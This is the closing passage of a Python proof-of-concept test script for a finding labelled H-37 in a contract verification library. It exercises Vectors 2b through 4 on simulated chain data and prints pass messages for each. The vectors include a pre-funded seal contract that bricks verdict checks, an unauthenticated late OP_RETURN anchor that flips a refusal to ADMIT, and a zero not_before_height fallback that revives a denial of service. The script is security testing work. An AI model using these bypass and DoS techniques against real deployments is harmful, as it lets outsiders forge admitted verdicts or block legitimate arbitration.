            "contract_id": cid_2b, "genesis": GENESIS, "issued_at": ch2b["now"] - 60, "network": "main",
            "reason": "breach", "termination_branch": "arbiter", "type": "seallink-termination/1",
        },
        [k_m2b["sk"]],
    )
    r2b_verd = v.verify_verdict(verd_2b, c_2b, _clean_ch(ch2b))
    r2b_term = v.verify_termination(term_2b, c_2b, _clean_ch(ch2b))
    assert (r2b_verd.verdict, r2b_verd.refusal_code) == ("REFUSE", "NAME_HISTORY_UNAVAILABLE"), r2b_verd
    assert (r2b_term.verdict, r2b_term.refusal_code) == ("REFUSE", "NAME_HISTORY_UNAVAILABLE"), r2b_term
    print("[PASS] H-37 Vector 2b (EXPLOIT): Grant-anchored pre-funded seal contract ADMITS in verify_contract_assents (Step 2) but permanently bricks verify_verdict & verify_termination (Step 3 -> NAME_HISTORY_UNAVAILABLE)!")

    # =========================================================================
    # VECTOR 3: Unauthenticated late-0x07 forward shifting
    # =========================================================================
    ch3 = _make_chain(tip_h=750000)
    k3_o, k3_km, k3_clean = _kp("v3-o"), _kp("v3-km"), _kp("v3-clean")
    k3_b_o, k3_b_g = _kp("v3-bo"), _kp("v3-bg")
    reg3_a = {"txid": _h32("reg3-a"), "vout": 0}
    reg3_b = {"txid": _h32("reg3-b"), "vout": 0}
    # At h_seal=749100, Alice's link.grant IS k3_km (same as moderator_key!). At h=749300, Alice rotates to k3_clean.
    _add_name(
        ch3,
        "id/alice3",
        reg3_a,
        k3_o["owner_pol"],
        {"link": {"grant": k3_km["xonly"]}},
        first_h=748000,
        upd_h=749000,
        extra_updates=[{"txid": _h32("a3-rot"), "confirmed_height": 749300, "value": {"link": {"grant": k3_clean["xonly"]}}}],
    )
    _add_name(ch3, "id/bob3", reg3_b, k3_b_o["owner_pol"], {"link": {"grant": k3_b_g["xonly"]}}, first_h=748000, upd_h=749000)
    seal_tx3 = _h32("seal-v3")
    _add_tx(ch3, seal_tx3, 749100, {"0": {"script_pubkey_hex": seal_spk.hex(), "value_sat": 1000}})
    c_v3 = {
        "arbiter_signing_policy": {"m": 1, "pks": [k3_km["xonly"]]},
        "clause_commitments": [_h32("clause-v3")],
        "contract_salt": _h32("csalt-v3"),
        "genesis": GENESIS,
        "moderation": {"moderator_key": k3_km["xonly"], "moderator_kind": "person", "rules_sha256": _h32("rules-v3")},
        "network": "main",
        "parties": [
            {"name_pin": {"name": "id/alice3", "owner_policy": k3_o["owner_pol"], "registration": reg3_a}, "party_id": "p1", "role": "issuer", "signing_policy": {"m": 1, "pks": [k3_clean["xonly"]]}},
            {"name_pin": {"name": "id/bob3", "owner_policy": k3_b_o["owner_pol"], "registration": reg3_b}, "party_id": "p2", "role": "recipient", "signing_policy": {"m": 1, "pks": [k3_b_g["xonly"]]}},
        ],
        "profile": "seallink/service-v1",
        "seal": {"script_policy": seal_pol, "txid": seal_tx3, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_before_height": 749100},
    }
    cid_v3 = sl.object_id(c_v3)
    verd_v3 = sl.sign_envelope(
        {
            "contract_id": cid_v3, "genesis": GENESIS, "grant_id": _h32("gid-v3"), "network": "main",
            "ordinal": 1, "request_salted_sha256": _h32("rq3"), "response_salted_sha256": _h32("rs3"),
            "rules_sha256": _h32("rules-v3"), "tip_height": 750000, "type": "seallink-verdict/1", "violated_rule": "r1",
        },
        [k3_km["sk"]],
    )
    # Negative control: at true formation height h_seal=749100, verify_verdict REFUSES WIRE_SIGNATURE!
    nc_v3 = v.verify_verdict(verd_v3, c_v3, _clean_ch(ch3))
    assert (nc_v3.verdict, nc_v3.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), nc_v3
    # Positive exploit: ANY third party broadcasts unauthenticated late 0x07(cid_v3) at h=749400 (even depth 1, non-Profile-W!)
    late_07_tx = _h32("late-unauth-0x07")
    ch3["txs"][late_07_tx] = {
        "block_hash": _bh(750000),
        "block_time": ch3["block_times"]["750000"],
        "confirmed_height": 750000,  # depth = 1 < operator_min_depth = 6, AND non-Profile-W legacy input!
        "inputs": [{"prev_txid": _h32("stranger"), "prev_vout": 0, "script_sig_hex": "deadbeef"}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x07, cid_v3).hex(), "value_sat": 0}},
    }
    res_v3_exp = v.verify_verdict(verd_v3, c_v3, _clean_ch(ch3), contract_anchor_txid=late_07_tx)
    assert res_v3_exp.verdict == "ADMIT", f"Expected Vector 3 late-0x07 bypass ADMIT, got {res_v3_exp}"
    print("[PASS] H-37 Vector 3 (EXPLOIT + NEG CONTROL): At h_seal=749100 -> REFUSE WIRE_SIGNATURE; unauthenticated depth-1 non-Profile-W late 0x07 -> ADMIT!")

    # =========================================================================
    # VECTOR 4: not_before_height == 0 live-tip fallback resurrects H-XM-01 DoS
    # =========================================================================
    ch4 = _make_chain(tip_h=750000)
    k4_o, k4_g, k4_mod = _kp("v4-o"), _kp("v4-g"), _kp("v4-mod")
    k4_bo, k4_bg = _kp("v4-bo"), _kp("v4-bg")
    reg4_a, reg4_b = {"txid": _h32("reg4-a"), "vout": 0}, {"txid": _h32("reg4-b"), "vout": 0}
    # At h=749000, Alice has clean link.grant=k4_g. At tip=750000, breaching Alice poisons link.grant = k4_mod!
    _add_name(
        ch4,
        "id/alice4",
        reg4_a,
        k4_o["owner_pol"],
        {"link": {"grant": k4_g["xonly"]}},
        first_h=748000,
        upd_h=749000,
        extra_updates=[{"txid": _h32("a4-poison"), "confirmed_height": 749990, "value": {"link": {"grant": k4_mod["xonly"]}}}],
    )
    _add_name(ch4, "id/bob4", reg4_b, k4_bo["owner_pol"], {"link": {"grant": k4_bg["xonly"]}}, first_h=748000, upd_h=749000)

    def _mk_sealless_contract(nb_h: int) -> dict[str, Any]:
        return {
            "clause_commitments": [_h32(f"cl4-{nb_h}")],
            "contract_salt": _h32(f"cs4-{nb_h}"),
            "genesis": GENESIS,
            "moderation": {"moderator_key": k4_mod["xonly"], "moderator_kind": "person", "rules_sha256": _h32("rules-v4")},
            "network": "main",
            "parties": [
                {"name_pin": {"name": "id/alice4", "owner_policy": k4_o["owner_pol"], "registration": reg4_a}, "party_id": "p1", "role": "issuer", "signing_policy": {"m": 1, "pks": [k4_g["xonly"]]}},
                {"name_pin": {"name": "id/bob4", "owner_policy": k4_bo["owner_pol"], "registration": reg4_b}, "party_id": "p2", "role": "recipient", "signing_policy": {"m": 1, "pks": [k4_bg["xonly"]]}},
            ],
            "profile": "seallink/service-v1",
            "type": "seallink-contract/1",
            "window": {"not_before_height": nb_h},
        }

    c_v4_zero = _mk_sealless_contract(0)  # schema-valid Uint53 not_before_height == 0!
    c_v4_pos = _mk_sealless_contract(749000)  # negative control: positive not_before_height == 749000
    v4_zero = sl.sign_envelope(
        {
            "contract_id": sl.object_id(c_v4_zero), "genesis": GENESIS, "grant_id": _h32("gid-v4z"), "network": "main",
            "ordinal": 1, "request_salted_sha256": _h32("rq4"), "response_salted_sha256": _h32("rs4"),
            "rules_sha256": _h32("rules-v4"), "tip_height": 750000, "type": "seallink-verdict/1", "violated_rule": "r1",
        },
        [k4_mod["sk"]],
    )
    v4_pos = sl.sign_envelope(
        {
            "contract_id": sl.object_id(c_v4_pos), "genesis": GENESIS, "grant_id": _h32("gid-v4p"), "network": "main",
            "ordinal": 1, "request_salted_sha256": _h32("rq4"), "response_salted_sha256": _h32("rs4"),
            "rules_sha256": _h32("rules-v4"), "tip_height": 750000, "type": "seallink-verdict/1", "violated_rule": "r1",
        },
        [k4_mod["sk"]],
    )
    # Positive exploit: not_before_height == 0 falls back to chain.tip_height=750000 -> breaching party DoS REFUSES WIRE_SIGNATURE!
    r4_dos = v.verify_verdict(v4_zero, c_v4_zero, _clean_ch(ch4))
    assert (r4_dos.verdict, r4_dos.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), r4_dos
    # Negative control: not_before_height == 749000 evaluates at 749000 (clean!) -> ADMITS despite tip poisoning!
    r4_nc = v.verify_verdict(v4_pos, c_v4_pos, _clean_ch(ch4))
    assert r4_nc.verdict == "ADMIT", r4_nc
    # Also verify unconfirmed/omitted contract.seal falls through Step 3 -> Step 4 (tip_height) causing the same DoS!
    c_v4_unconf = {**c_v4_zero, "seal": {"script_policy": seal_pol, "txid": _h32("unconf-seal-tx"), "vout": 0}}
    v4_unconf = sl.sign_envelope(
        {
            "contract_id": sl.object_id(c_v4_unconf), "genesis": GENESIS, "grant_id": _h32("gid-v4u"), "network": "main",
            "ordinal": 1, "request_salted_sha256": _h32("rq4"), "response_salted_sha256": _h32("rs4"),
            "rules_sha256": _h32("rules-v4"), "tip_height": 750000, "type": "seallink-verdict/1", "violated_rule": "r1",
        },
        [k4_mod["sk"]],
    )
    r4_unconf = v.verify_verdict(v4_unconf, c_v4_unconf, _clean_ch(ch4))
    assert (r4_unconf.verdict, r4_unconf.refusal_code) == ("REFUSE", "WIRE_SIGNATURE"), r4_unconf
    print("[PASS] H-37 Vector 4 (EXPLOIT + NEG CONTROL): not_before_height==0 & unconfirmed-seal fallthrough resurrect H-XM-01 DoS (REFUSE WIRE_SIGNATURE); positive not_before_height=749000 ADMITS!")
    print("ALL H-37 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
